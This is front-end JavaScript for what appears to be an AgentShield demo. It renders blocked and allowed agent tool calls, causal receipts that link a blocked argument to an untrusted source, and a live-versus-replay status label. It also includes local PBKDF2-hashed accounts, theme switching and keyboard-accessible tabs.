    el.dataset.verdict = isBlock ? "BLOCK" : "ALLOW";
    el.innerHTML = `
      <div class="cs-head">
        <span class="cs-n">${String(step.index).padStart(2, "0")}</span>
        <span class="cs-tool">${esc(step.tool)}()</span>
        <span class="cs-verdict">
          <span class="badge ${isBlock ? "block" : "allow"}">${isBlock ? "BLOCKED" : "ALLOW"}</span>
          ${rule ? `<span class="cs-rule">${esc(rule)}</span>` : ""}
        </span>
      </div>
      ${argPairs ? `<div class="cs-block"><span class="cs-k">arguments</span><div class="cs-args">${argPairs}</div></div>` : ""}
      <div class="cs-block"><span class="cs-k">result</span>${note}</div>`;
    el.addEventListener("click", () => {
      $$(".cs").forEach((x) => x.classList.remove("is-sel"));
      el.classList.add("is-sel");
      state.run = run;
      renderInspector(step);
    });
    body.appendChild(el);
  });
  body.appendChild(foot);
}

/* ─────────────────── standalone receipt (the sixth screen) ───────────────── */

/** The receipt, alone, from the run already in memory. Nothing is refetched and
 *  nothing is recomputed — this is the same decision, rendered big. */
function renderStandaloneReceipt() {
  const run = state.cmp.on;
  const step = (run?.steps || []).find((s) => s.decision && s.decision.verdict === "BLOCK");
  const body = $("#rcpt-body");
  if (!step || !body) return false;

  const d = step.decision;
  const rule = d.rule;
  const ev = (d.evidence || [])[0] || null;
  const span = ev
    ? (typeof ev.chunk_span === "string" ? ev.chunk_span : (ev.chunk_span && ev.chunk_span.text) || "")
    : "";
  const receiptId = `${run.run_id}-${String(step.index).padStart(2, "0")}`;

  $("#rcpt-meta").textContent = `synthetic data · ${receiptId}`;
  $("#rcpt-title").textContent =
    `Causal receipt · step ${String(step.index).padStart(2, "0")} · ${step.tool}()`;

  const argPairs = step.args
    ? Object.entries(step.args)
        .map(([k, v]) => `<b>${esc(k)}</b> = “${esc(String(v ?? "").slice(0, 160))}”`)
        .join(" · ")
    : "—";

  body.innerHTML = `
    <div class="chain" data-verdict="${esc(d.verdict)}">
      <div class="node" data-trust="${esc((ev && ev.trust) || "UNTRUSTED")}">
        <div class="node-h">
          <span class="node-t">source</span>
          <span class="pill" data-trust="${esc((ev && ev.trust) || "UNTRUSTED")}">${esc((ev && ev.trust) || "untrusted")}</span>
          <span class="node-src" style="margin-left:auto">${esc((ev && ev.source) || "—")}</span>
        </div>
        <div class="node-body"><span class="hit">${esc(String(span).trim().slice(0, 260) || "—")}</span></div>
      </div>
      <div class="node">
        <div class="node-h"><span class="node-t">argument</span>
          <span class="node-src" style="margin-left:auto">${esc(step.tool)}().${esc((ev && ev.argument) || "—")}</span></div>
        <div class="node-body">${argPairs}</div>
      </div>
      ${rule ? `
      <div class="node" data-trust="POLICY">
        <div class="node-h"><span class="node-t">policy</span>
          <span class="pill" data-trust="POLICY">${esc(String(rule.severity || "rule").toUpperCase())}</span>
          <span class="node-src" style="margin-left:auto">match ${Math.round(((ev && ev.ratio) || 0) * 100)}% (1/1)</span></div>
        <div class="node-body"><b>${esc(rule.rule_id)}</b> — ${esc(rule.plain)}</div>
      </div>` : ""}
      <div class="node" data-trust="UNTRUSTED">
        <div class="node-h"><span class="node-t">verdict</span>
          <span class="pill" data-trust="UNTRUSTED">${esc(d.verdict)}</span></div>
        <div class="node-body">${esc(rule ? rule.detail : "no rule fired")}</div>
        <div class="rcpt-verdict">
          <b>${esc(d.verdict)} · not executed</b>
          <span>${(d.latency_ms || 0).toFixed(3)} ms · ${d.chunks_inspected} chunks inspected</span>
        </div>
      </div>
    </div>`;
  return true;
}

function openStandaloneReceipt() {
  const dlg = $("#dlg-receipt");
  if (!dlg) return;
  if (!renderStandaloneReceipt()) return;      // nothing to show until a blocked run exists
  openModal(dlg, { trigger: $("#cmp-ev-open"), focus: "#rcpt-close" });
}

function closeStandaloneReceipt() {
  const dlg = $("#dlg-receipt");
  if (dlg) closeModal(dlg, { returnTo: $("#cmp-ev-open") });
}

/* ───────────────────────────── wiring ───────────────────────────── */

function receiptAsText() {
  const run = state.run;
  if (!run || !state.selectedStep) return "";
  const st = state.selectedStep;
  const d = st.decision || {};
  const lines = [
    `AgentShield receipt ${run.run_id}-${String(st.index).padStart(2, "0")}`,
    `scenario   ${run.scenario_id} — ${run.title}`,
    `task       ${run.task}`,
    `tool       ${st.tool}(${Object.entries(st.args || {}).map(([k, v]) =>
      `${k}=${JSON.stringify(String(v).slice(0, 80))}`).join(", ")})`,
    `verdict    ${d.verdict}${d.rule ? ` by ${d.rule.rule_id}` : ""}`,
    d.rule ? `why        ${String(d.rule.plain).trim()}` : "",
    d.rule ? `detail     ${d.rule.detail}` : "",
    `latency    ${(d.latency_ms || 0).toFixed(3)} ms · chunks inspected ${d.chunks_inspected}`,
    `policy     ${run.policy_enabled ? "on" : "off"}`,
    "",
  ].filter(Boolean);
  return lines.join("\n");
}

async function copyReceipt(btn) {
  const text = receiptAsText();
  if (!text) return;
  try {
    await navigator.clipboard.writeText(text);
  } catch {
    const ta = document.createElement("textarea");
    ta.value = text; document.body.appendChild(ta); ta.select();
    document.execCommand("copy"); ta.remove();
  }
  btn.textContent = "copied";
  btn.classList.add("is-done");
  setTimeout(() => { btn.textContent = "Copy"; btn.classList.remove("is-done"); }, 1600);
}

function wireViews() {
  $$(".view-btn").forEach((b) => b.addEventListener("click", () => setView(b.dataset.view)));
  const cta = $("#cta-console");                     // "Run the 90-second proof"
  if (cta) cta.addEventListener("click", runGuidedProof);
  const cta3 = $("#cta-console-2");                  // "Open the console →"
  if (cta3) cta3.addEventListener("click", () => {
    if (!state.selected) selectScenario("A01");
    setView("console");
  });
  const ctaFoot = $("#cta-console-footer");          // "Open the console →" in the footer
  if (ctaFoot) ctaFoot.addEventListener("click", () => {
    if (!state.selected) selectScenario("A01");
    setView("console");
  });
  const cta2 = $("#cta-open-console");               // "Open scenario console"
  if (cta2) cta2.addEventListener("click", () => {
    if (!state.selected) selectScenario("A01");
    setView("console");
  });
  const skip = $("#btn-skip");
  if (skip) skip.addEventListener("click", skipAnimation);

  // screen six · the receipt on its own
  const evOpen = $("#cmp-ev-open");
  if (evOpen) evOpen.addEventListener("click", openStandaloneReceipt);
  const rcptDlg = $("#dlg-receipt");
  if (rcptDlg) $("#rcpt-close")?.addEventListener("click", closeStandaloneReceipt);
  $("#btn-cmp-run").addEventListener("click", () => runCompare());
  const now = $("#btn-cmp-now");
  if (now) now.addEventListener("click", () => runCompare({ instant: true }));

  const copyBtn = $("#btn-copy-receipt");
  if (copyBtn) copyBtn.addEventListener("click", () => copyReceipt(copyBtn));

  const exportBtn = $("#btn-policy-export");
  if (exportBtn) exportBtn.addEventListener("click", () => window.open("/api/policy.txt", "_blank"));

  const keys = $("#keys");
  if (keys) {
    $("#keys-close")?.addEventListener("click", () => closeModal(keys));
    document.querySelectorAll('[data-close="keys"]').forEach((el) =>
      el.addEventListener("click", () => closeModal(keys)));
  }

  // §9 · "Known limitations" opens the summary a judge will look for anyway.
  const limits = $("#limits");
  const limitsBtn = $("#btn-limits");
  if (limitsBtn && limits) {
    limitsBtn.addEventListener("click", () => openModal(limits, { trigger: limitsBtn }));
    $("#limits-close")?.addEventListener("click", () => closeModal(limits));
  }

  // WAI-ARIA tab pattern: arrows move selection, Home/End jump, only the active tab is tabbable.
  function wireTabs(containerSel, onPick) {
    const tabs = $$(`${containerSel} [role="tab"]`);
    tabs.forEach((tab, i) => {
      tab.addEventListener("keydown", (e) => {
        const key = e.key;
        let next = null;
        if (key === "ArrowRight" || key === "ArrowDown") next = tabs[(i + 1) % tabs.length];
        else if (key === "ArrowLeft" || key === "ArrowUp") next = tabs[(i - 1 + tabs.length) % tabs.length];
        else if (key === "Home") next = tabs[0];
        else if (key === "End") next = tabs[tabs.length - 1];
        else if (key === " " || key === "Enter") { e.preventDefault(); onPick(tab); return; }
        if (!next) return;
        e.preventDefault();
        onPick(next);
        next.focus();
      });
    });
  }

  function selectTab(tabs, chosen) {
    tabs.forEach((t) => {
      const on = t === chosen;
      t.classList.toggle("is-on", on);
      t.setAttribute("aria-selected", on ? "true" : "false");
      t.tabIndex = on ? 0 : -1;
    });
  }

  wireTabs(".views", (tab) => setView(tab.dataset.view));
  wireTabs(".seg", (tab) => {
    selectTab($$('.seg [role="tab"]'), tab);
    state.filter = tab.dataset.filter;
    renderRail();
  });
  document.addEventListener("keydown", (e) => {
    const tag = document.activeElement?.tagName;
    if (tag === "INPUT" || tag === "TEXTAREA") return;
    if (isModalOpen()) return;          // the modal layer owns Escape and Tab while a dialog is open
    if (e.metaKey || e.ctrlKey || e.altKey) return;

    if (e.key === "?") {
      const sheet = $("#keys");
      if (!sheet) return;
      if (sheet.classList.contains("is-open")) closeModal(sheet); else openModal(sheet);
      return;
    }
    if (e.key.toLowerCase() === "p") { $("#btn-theme")?.click(); return; }
    if (e.key.toLowerCase() === "r") {
      // Click the real control rather than calling the function: the button carries the
      // policy-toggle state, and a shortcut must never run a different configuration.
      if (state.view === "compare") $("#btn-cmp-run")?.click();
      else if (state.view === "console") $("#btn-run")?.click();
      return;
    }
    const map = { "1": "overview", "2": "console", "3": "compare", "4": "gallery" };
    if (map[e.key] && !$("#keys")?.classList.contains("is-open")) setView(map[e.key]);
  });
  // Enter runs whatever the current view's primary action is
  document.addEventListener("keydown", (e) => {
    if (e.key !== "Enter" || e.metaKey || e.ctrlKey) return;
    if (!$("#drawer").hidden) return;
    if (document.activeElement?.tagName === "BUTTON") return;
    if (state.view === "compare") runCompare();
  });
}


/* ─────────────────────── planner badge / toggle ─────────────────────── */

function paintHonesty() {
  const el = $("#honesty-mode");
  const bar = $(".honesty-bar");
  if (!el) return;
  // Selecting a planner is not evidence: the label may only read LIVE once a live run has
  // actually returned data in this session. Otherwise the honest word is REPLAY.
  const live = state.planner === "llm" && state.liveEvidence === true;
  el.textContent = live
    ? "LIVE MODEL · SYNTHETIC DATA · INERT TOOLS · NO EXTERNAL EGRESS"
    : "DETERMINISTIC REPLAY · SYNTHETIC DATA · INERT TOOLS · NO EXTERNAL EGRESS";
  bar?.classList.toggle("is-live", live);
}

function paintPlanner() {
  paintHonesty();
  const badge = $("#planner-badge");
  const btn = $("#btn-planner");
  const live = state.planner === "llm";

  // The badge is a square, like the theme toggle: a filled dot says which planner is driving
  // and the words live in the tooltip + accessible name. Tests and screen readers still get
  // the exact state; the header stops shouting it.
  const words = live ? "LIVE LLM" : "OFFLINE · REPLAY";
  badge.innerHTML = "<i></i>";
  badge.setAttribute("aria-label", `Planner: ${words}`);
  badge.title = `Planner: ${words}`;
  badge.dataset.state = live ? "live" : "replay";
  badge.classList.toggle("is-live", live);

  const enabled = Object.entries(state.providers || {}).filter(([, v]) => v).map(([k]) => k);
  if (btn) {
    btn.hidden = enabled.length === 0;
    btn.textContent = live ? "Use replay" : "Use live model";
    btn.title = enabled.length
      ? `Models configured: ${enabled.join(", ")}`
      : "No API key configured — replay only";
  }
}

document.addEventListener("click", (e) => {
  if (e.target.id !== "btn-planner") return;
  state.planner = state.planner === "llm" ? "scripted" : "llm";
  state.liveEvidence = false;          // a planner choice is not a live run
  paintPlanner();
});


/* ───────────────────────── palette ───────────────────────── */

const THEME_KEY = "agentshield.theme";
const THEMES = [
  ["ledger", "Dark"],
  ["broadside", "Light"],
];

function currentTheme() {
  const t = document.body.dataset.theme;
  return THEMES.some(([k]) => k === t) ? t : "ledger";
}

function setTheme(theme) {
  document.body.dataset.theme = theme;
  const btn = $("#btn-theme");
  if (btn) {
    const i = THEMES.findIndex(([k]) => k === theme);
    const [key, label] = THEMES[(i + 1 + THEMES.length) % THEMES.length];
    // the control is an icon pair: CSS shows the moon under the dark palette and the sun under
    // the light one. The accessible name is the only place the word still appears.
    const name = $(`#theme-name`);
    if (name) name.textContent = THEMES[i][1];
    btn.title = `Palette: ${THEMES[i][1]} — switch to ${label}`;
    btn.setAttribute("aria-label", `Palette: ${THEMES[i][1]}. Switch to ${label}`);
    btn.dataset.current = theme;
  }
  try { localStorage.setItem(THEME_KEY, theme); } catch { /* sandboxed */ }
}

/** Swap the palette as a circle growing out of the button, over the whole window.
 *  View Transitions does the snapshot; the CSS keyframe does the reveal. Both are
 *  optional — an unsupported browser, or reduced motion, gets an instant swap. */
function swapThemeFrom(theme, btn) {
  const reduce = window.matchMedia("(prefers-reduced-motion: reduce)").matches;
  if (typeof document.startViewTransition !== "function" || reduce) { setTheme(theme); return; }

  const box = btn.getBoundingClientRect();
  const x = box.left + box.width / 2;
  const y = box.top + box.height / 2;
  const reach = Math.hypot(Math.max(x, innerWidth - x), Math.max(y, innerHeight - y));
  const root = document.documentElement;
  root.style.setProperty("--tx", `${x}px`);
  root.style.setProperty("--ty", `${y}px`);
  root.style.setProperty("--tr", `${Math.ceil(reach)}px`);
  document.startViewTransition(() => setTheme(theme));
}

document.addEventListener("click", (e) => {
  // the control holds two <svg> icons now, so the click lands on a child, not the button
  if (!(e.target instanceof Element)) return;
  const btn = e.target.closest("#btn-theme");
  if (!btn) return;
  const i = THEMES.findIndex(([k]) => k === currentTheme());
  swapThemeFrom(THEMES[(i + 1) % THEMES.length][0], btn);
});

(function initTheme() {
  // The bound report (light) is the default: a first-time reader arrives on paper, and the
  // dark palette is one click away. A saved choice still wins.
  let saved = "broadside";
  try { saved = localStorage.getItem(THEME_KEY) || "broadside"; } catch { /* sandboxed */ }
  setTheme(saved);
})();

/* ───────────────────── access :: local accounts ─────────────────────
   The gate used to take any name at all. It now checks one. Accounts live in this browser
   (localStorage) and the passphrase is hashed with PBKDF2-SHA256 — 210,000 rounds, a random
   16-byte salt, 256-bit output — through WebCrypto. Nothing is transmitted: there is no
   account server, and the hash never leaves the device. Five wrong passphrases pause the
   form for thirty seconds, so guessing is not free. Guest access is one deliberate click
   away for a judge who does not want an account. */

const ACCOUNTS_KEY = "agentshield.accounts.v1";
const SESSION_KEY = "agentshield.session.v1";
const LOCK_KEY = "agentshield.lock.v1";
const KDF_ITERATIONS = 210000;
const MIN_PASS = 8;
const MAX_ATTEMPTS = 5;
const LOCKOUT_MS = 30000;

const session = { name: "", email: "", role: "", guest: false };

const nameKey = (n) => String(n || "").trim().toLowerCase();
const hexOf = (buf) =>
  [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, "0")).join("");

function readJSON(key, fallback) {
  try { return JSON.parse(localStorage.getItem(key) || "null") ?? fallback; }
  catch { return fallback; }
}
function writeJSON(key, value) {
  try { localStorage.setItem(key, JSON.stringify(value)); return true; }
  catch { return false; }
}

const loadAccounts = () => readJSON(ACCOUNTS_KEY, {});
const saveAccounts = (a) => writeJSON(ACCOUNTS_KEY, a);

/** PBKDF2-SHA256 via WebCrypto. Returns null when the page has no usable crypto
    (file:// and plain-http origins do not expose crypto.subtle). */
async function hashPassphrase(passphrase, saltHex, iterations) {
  const subtle = globalThis.crypto && globalThis.crypto.subtle;
  if (!subtle) return null;
  const enc = new TextEncoder();
  const salt = new Uint8Array((saltHex.match(/.{1,2}/g) || []).map((h) => parseInt(h, 16)));
  const base = await subtle.importKey("raw", enc.encode(passphrase), "PBKDF2", false, ["deriveBits"]);
  const bits = await subtle.deriveBits(
    { name: "PBKDF2", salt, iterations, hash: "SHA-256" }, base, 256);
  return hexOf(bits);
}

function newSalt() {
  const a = new Uint8Array(16);
  (globalThis.crypto || {}).getRandomValues?.(a);
  return hexOf(a);
}

/** Equal-time comparison for the stored hash. */
function sameHash(a, b) {
  if (!a || !b || a.length !== b.length) return false;
  let diff = 0;
  for (let i = 0; i < a.length; i += 1) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return diff === 0;
}

const NAME_RE = /^[\p{L}\p{N}][\p{L}\p{N} .'’_-]{1,39}$/u;

function validateName(name) {
  const n = String(name || "").trim();
  if (!n) return "Enter a display name.";
  if (n.length < 2) return "A display name needs at least 2 characters.";
  if (n.length > 40) return "Keep the display name to 40 characters or fewer.";
  if (!NAME_RE.test(n)) return "Use letters, numbers, spaces and . ' _ - only.";
  return "";
}

/* attempts, per account name, kept in localStorage so a reload is not a reset */
function lockState() { return readJSON(LOCK_KEY, {}); }
function lockFor(key) {
  const rec = lockState()[key];
  if (!rec || !rec.until) return 0;
  return Math.max(0, rec.until - Date.now());
}

async function signUp({ name, email, role, pass, pass2 }) {
  const bad = validateName(name);
  if (bad) return { error: bad, field: "name" };
  if ((pass || "").length < MIN_PASS) {
    return { error: `Use at least ${MIN_PASS} characters for the passphrase.`, field: "pass" };
  }
  if (pass !== pass2) return { error: "The two passphrases do not match.", field: "pass2" };
  const accounts = loadAccounts();
  const key = nameKey(name);
  if (accounts[key]) {
    return { error: `An account called “${name.trim()}” already exists in this browser. Sign in instead.`, field: "name" };
  }
  const salt = newSalt();
  const hash = await hashPassphrase(pass, salt, KDF_ITERATIONS);
  if (!hash) {
    return { error: "This page cannot hash locally (file:// or an insecure origin). Use Continue as guest." };
  }
  accounts[key] = {
    name: name.trim(),
    email: (email || "").trim(),
    role: (role || "").trim(),
    salt, hash, iterations: KDF_ITERATIONS, algo: "PBKDF2-SHA256",
    createdAt: new Date().toISOString(),
  };
  if (!saveAccounts(accounts)) {
    return { error: "This browser refused to store the account (private mode?). Use Continue as guest." };
  }
  return { account: accounts[key] };
}

async function signIn({ name, pass }) {
  const key = nameKey(name);
  if (!key) return { error: "Enter your display name.", field: "name" };
  const wait = lockFor(key);
  if (wait) {
    return { error: `Too many attempts. Try again in ${Math.ceil(wait / 1000)} s.` };
  }
  const accounts = loadAccounts();
  const account = accounts[key];
  if (!account) {
    return {
      error: `No account called “${String(name).trim()}” in this browser. Create one — it takes a few seconds.`,
      field: "name", offerSignup: true,
    };
  }
  if (!pass) return { error: "Enter your passphrase.", field: "pass" };
  const hash = await hashPassphrase(pass, account.salt, account.iterations || KDF_ITERATIONS);
  if (!hash) {
    return { error: "This page cannot hash locally (file:// or an insecure origin). Use Continue as guest." };
  }
  if (!sameHash(hash, account.hash)) {
    const locks = lockState();
    const rec = locks[key] || { fails: 0, until: 0 };
    rec.fails += 1;
    if (rec.fails >= MAX_ATTEMPTS) {
      rec.until = Date.now() + LOCKOUT_MS;
      rec.fails = 0;
      locks[key] = rec;
      writeJSON(LOCK_KEY, locks);
      return { error: `That passphrase is wrong. Too many attempts — wait ${LOCKOUT_MS / 1000} s.`, field: "pass" };
    }
    locks[key] = rec;
    writeJSON(LOCK_KEY, locks);
    return {
      error: `That passphrase is not right. ${MAX_ATTEMPTS - rec.fails} attempt${MAX_ATTEMPTS - rec.fails === 1 ? "" : "s"} left before a ${LOCKOUT_MS / 1000}-second pause.`,
      field: "pass",
    };
  }
  const locks = lockState();
  delete locks[key];
  writeJSON(LOCK_KEY, locks);
  return { account };
}

function persistSession(profile) {
  try {
    sessionStorage.setItem(SESSION_KEY, JSON.stringify({
      name: profile.name, email: profile.email || "", role: profile.role || "",
      guest: !!profile.guest,
    }));
  } catch { /* private mode: the session simply does not survive a reload */ }
}

function clearSession() {
  try { sessionStorage.removeItem(SESSION_KEY); } catch { /* ignore */ }
}

function enterWorkspace(profile, opts = {}) {
  session.name = (profile.name || "").trim() || "Guest";
  session.email = (profile.email || "").trim();
  session.role = (profile.role || "").trim();
  session.guest = !!profile.guest;
  persistSession({ ...profile, name: session.name });

  document.body.dataset.auth = "in";
  const who = $("#who");
  if (who) {
    who.innerHTML = `<span class="who-name">${esc(session.name)}</span>`;
    who.hidden = false;
    who.title = session.guest
      ? "Guest session · no account"
      : (session.role ? `${session.name} · ${session.role}` : session.name);
  }
  const out = $("#btn-signout");
  if (out) out.hidden = false;

  setView("overview");
  renderTicker();
  if (opts.restore) return;
  const h = $("#view-overview h1") || $(".lh-title");
  if (h) { h.setAttribute("tabindex", "-1"); h.focus({ preventScroll: true }); }
}

function signOut() {
  clearSession();
  session.name = session.email = session.role = "";
  session.guest = false;
  ["#acc-name", "#acc-email", "#acc-pass", "#acc-name-new", "#acc-email-new",
   "#acc-role-new", "#acc-pass-new", "#acc-pass2-new"]
    .forEach((sel) => { const el = $(sel); if (el) { el.value = ""; el.removeAttribute("aria-invalid"); } });

  document.body.dataset.auth = "out";
  const who = $("#who"); if (who) { who.textContent = ""; who.hidden = true; }
  const out = $("#btn-signout"); if (out) out.hidden = true;

  setView("access");
  // the gate always comes back on Sign in: a signed-out reader is not mid-signup
  $("#acc-tab-signin")?.click();
  const goto = $("#acc-goto-signup");
  if (goto) goto.textContent = "Create an account";
  const first = $("#acc-name");
  if (first) first.focus();
}

(function wireAccess() {
  const form = $("#acc-form");
  if (!form) return;

  const status = $("#acc-status");
  const tabs = $$(".acc-tab");
  const panes = { signin: $("#acc-pane-signin"), signup: $("#acc-pane-signup") };
  const errSignin = $("#acc-error-signin");
  const errSignup = $("#acc-error-signup");
  let mode = "signin";
  let busy = false;

  const say = (msg) => { if (status) status.textContent = msg || ""; };
  function showError(msg) {
    const box = mode === "signup" ? errSignup : errSignin;
    const other = mode === "signup" ? errSignin : errSignup;
    if (other) { other.hidden = true; other.textContent = ""; }
    if (!box) return;
    box.textContent = msg || "";
    box.hidden = !msg;
    if (msg) box.scrollIntoView({ block: "nearest" });
  }
  function markInvalid(which) {
    const map = {
      signin: { name: "#acc-name", pass: "#acc-pass" },
      signup: { name: "#acc-name-new", pass: "#acc-pass-new", pass2: "#acc-pass2-new" },
    }[mode] || {};
    Object.entries(map).forEach(([k, sel]) => {
      const el = $(sel);
      if (!el) return;
      if (k === which) { el.setAttribute("aria-invalid", "true"); el.focus(); }
      else el.removeAttribute("aria-invalid");
    });
  }

  /* WAI-ARIA tabs: arrow keys move *focus* inside the tablist and activate as they go, while
     an explicit activation (click, Enter/Space) is what carries focus into the panel. Moving
     focus out of the tablist on every arrow press would strand a keyboard user in a text field
     with the tab strip no longer reachable by arrows. */
  function pickMode(next, opts = {}) {
    mode = next in panes ? next : "signin";
    tabs.forEach((t) => {
      const on = t.dataset.pane === mode;
      t.classList.toggle("is-on", on);
      t.setAttribute("aria-selected", on ? "true" : "false");
      t.tabIndex = on ? 0 : -1;
      if (on && opts.focusTab) t.focus();
    });
    Object.entries(panes).forEach(([k, el]) => { if (el) el.hidden = k !== mode; });
    say("");
    showError("");
    const first = panes[mode]?.querySelector("input");
    if (first && opts.focusPane) first.focus();
  }

  tabs.forEach((tab, i) => {
    tab.addEventListener("click", () => pickMode(tab.dataset.pane, { focusPane: true }));
    tab.addEventListener("keydown", (e) => {
      if (e.key !== "ArrowRight" && e.key !== "ArrowLeft") return;
      e.preventDefault();
      const next = tabs[(i + (e.key === "ArrowRight" ? 1 : tabs.length - 1)) % tabs.length];
      pickMode(next.dataset.pane, { focusTab: true });
    });
  });

  $("#acc-goto-signup")?.addEventListener("click", () => {
    pickMode("signup", true);
    const carry = ($("#acc-name")?.value || "").trim();
    if (carry && $("#acc-name-new")) $("#acc-name-new").value = carry;
  });

  function setBusy(on, label) {
    busy = on;
    form.setAttribute("aria-busy", on ? "true" : "false");
    $$(".acc-submit").forEach((b) => { b.disabled = on; });
    if (on) say(label || "Checking…");
  }

  form.addEventListener("submit", async (e) => {
    e.preventDefault();
    if (busy) return;
    const read = (sel) => $(sel)?.value || "";
    showError("");

    if (mode === "signup") {
      const want = {
        name: read("#acc-name-new"), email: read("#acc-email-new").trim(),
        role: read("#acc-role-new").trim(),
        pass: read("#acc-pass-new"), pass2: read("#acc-pass2-new"),
      };
      setBusy(true, "Hashing the passphrase…");
      const res = await signUp(want);
      setBusy(false);
      if (res.error) {
        showError(res.error);
        if (res.field) markInvalid(res.field);
        return;
      }
      say("");
      enterWorkspace({ ...res.account, guest: false });
      return;
    }

    const want = { name: read("#acc-name").trim(), pass: read("#acc-pass") };
    setBusy(true, "Checking the account…");
    const res = await signIn(want);
    setBusy(false);
    if (res.error) {
      showError(res.error);
      if (res.field) markInvalid(res.field);
      if (res.offerSignup) {
        const btn = $("#acc-goto-signup");
        if (btn) btn.textContent = "Create this account instead";
      }
      return;
    }
    say("");
    enterWorkspace({ ...res.account, guest: false });
  });

  /* the deliberate no-account door: no name to invent, nothing stored */
  $("#acc-guest")?.addEventListener("click", () => {
    enterWorkspace({ name: "Guest", guest: true });
  });

  $("#btn-signout")?.addEventListener("click", () => {
    const dlg = $("#confirm-out");
    if (dlg) openModal(dlg, { focus: "#confirm-out-cancel" });
  });
  $("#confirm-out-cancel")?.addEventListener("click", () => closeModal($("#confirm-out")));
  $("#confirm-out-ok")?.addEventListener("click", () => {
    closeModal($("#confirm-out"), { returnTo: $("#acc-name") });
    signOut();
  });

  /* a session survives a reload — signing in again on every refresh would be a lie about
     what an account is. Guests are restored too; signing out is the only way back. */
  const stored = (() => {
    try { return JSON.parse(sessionStorage.getItem(SESSION_KEY) || "null"); }
    catch { return null; }
  })();
  if (stored && stored.name) {
    if (stored.guest) enterWorkspace(stored, { restore: true });
    else {
      const account = loadAccounts()[nameKey(stored.name)];
      if (account) enterWorkspace({ ...account, guest: false }, { restore: true });
      else clearSession();
    }
  }
})();

/* ── the pinned chrome is measured, not assumed ────────────────────────────
   The honesty strip parks under the top row, but the top row is not 56 px at every
   width: below 1100 px it wraps to 60 px, 106 px or 138 px depending on the viewport,
   so the strip (hard-coded at 46 px) slid up over the logo and the theme toggle — the
   nav row looked like it had scrolled away while the strip stayed. Read the real height
   and publish it as --chrome-h; every width then stacks the two rows correctly. */
(() => {
  const top = document.querySelector(".topbar");
  const hon = document.querySelector(".honesty-bar");
  if (!top || !hon) return;
  let raf = 0;
  const sync = () => {
    raf = 0;
    const h = Math.round(top.getBoundingClientRect().height);
    document.documentElement.style.setProperty("--chrome-h", h + "px");
    hon.style.top = h + "px";
  };
  const queue = () => { if (!raf) raf = requestAnimationFrame(sync); };
  sync();
  addEventListener("resize", queue, { passive: true });
  addEventListener("orientationchange", queue, { passive: true });
  document.addEventListener("click", queue, true);
  if (document.fonts && document.fonts.ready) document.fonts.ready.then(queue);
  if (window.ResizeObserver) new ResizeObserver(queue).observe(top);
})();


/* ── the outcome card folds while you read, and comes back at the top ──────────
   The card is the answer; the trace is the evidence. When the pointer or the keyboard
   scrolls the trace, the answer collapses to its headline so the evidence gets the room,
   and it unfolds again the moment the trace is back at the top. It never collapses on its
   own: a run resets the trace to 0, so the card you just earned stays where it was. */
(() => {
  const stage = document.querySelector("#stage");
  const wrap = stage && stage.querySelector(".trace-wrap");
  if (!stage || !wrap) return;
  const FOLD_AT = 28;           // px of trace scroll before the card folds
  const UNFOLD_AT = 8;          // ... and the hysteresis that keeps it from flickering back
  const FOLD_ROOM = 90;         // ... and only when there is that much evidence to make room for
  let raf = 0;
  const sync = () => {
    raf = 0;
    /* Folding the card gives the trace more room — which moves the scroll position that
       decided to fold. On a short window (the empty state is only ~30 px taller than its
       box) that feedback loop flips the class on every wheel tick and the card visibly
       vibrates. Two guards, both cheap: never fold unless the trace really has somewhere
       to go, and never unfold until the trace is genuinely back at the top. */
    const room = wrap.scrollHeight - wrap.clientHeight;
    const folded = stage.classList.contains("is-reading");
    /* Before the first run the trace holds three explainer cards and nothing else: there is
       no evidence to make room for, and folding it moves the very scroll position that
       decided to fold — the class then flips on every wheel tick. */
    const evidence = !wrap.querySelector(".trace > .empty");
    const fold = evidence && room >= FOLD_ROOM && wrap.scrollTop > (folded ? UNFOLD_AT : FOLD_AT);
    if (stage.classList.contains("is-reading") !== fold) {
      stage.classList.toggle("is-reading", fold);
      const card = stage.querySelector(".outcome");
      if (card) card.setAttribute("aria-expanded", String(!fold));
    }
  };
  const queue = () => { if (!raf) raf = requestAnimationFrame(sync); };
  wrap.addEventListener("scroll", queue, { passive: true });
  sync();
  // a run re-renders the trace; the card must be unfolded again when the evidence resets
  const run = document.querySelector("#btn-run");
  if (run) run.addEventListener("click", () => {
    stage.classList.remove("is-reading");
    wrap.scrollTop = 0;
    // the panels are the only scrollers in this view; if anything moved the page, put it back
    if (window.scrollY) window.scrollTo(0, 0);
    queue();
  }, { passive: true });
})();
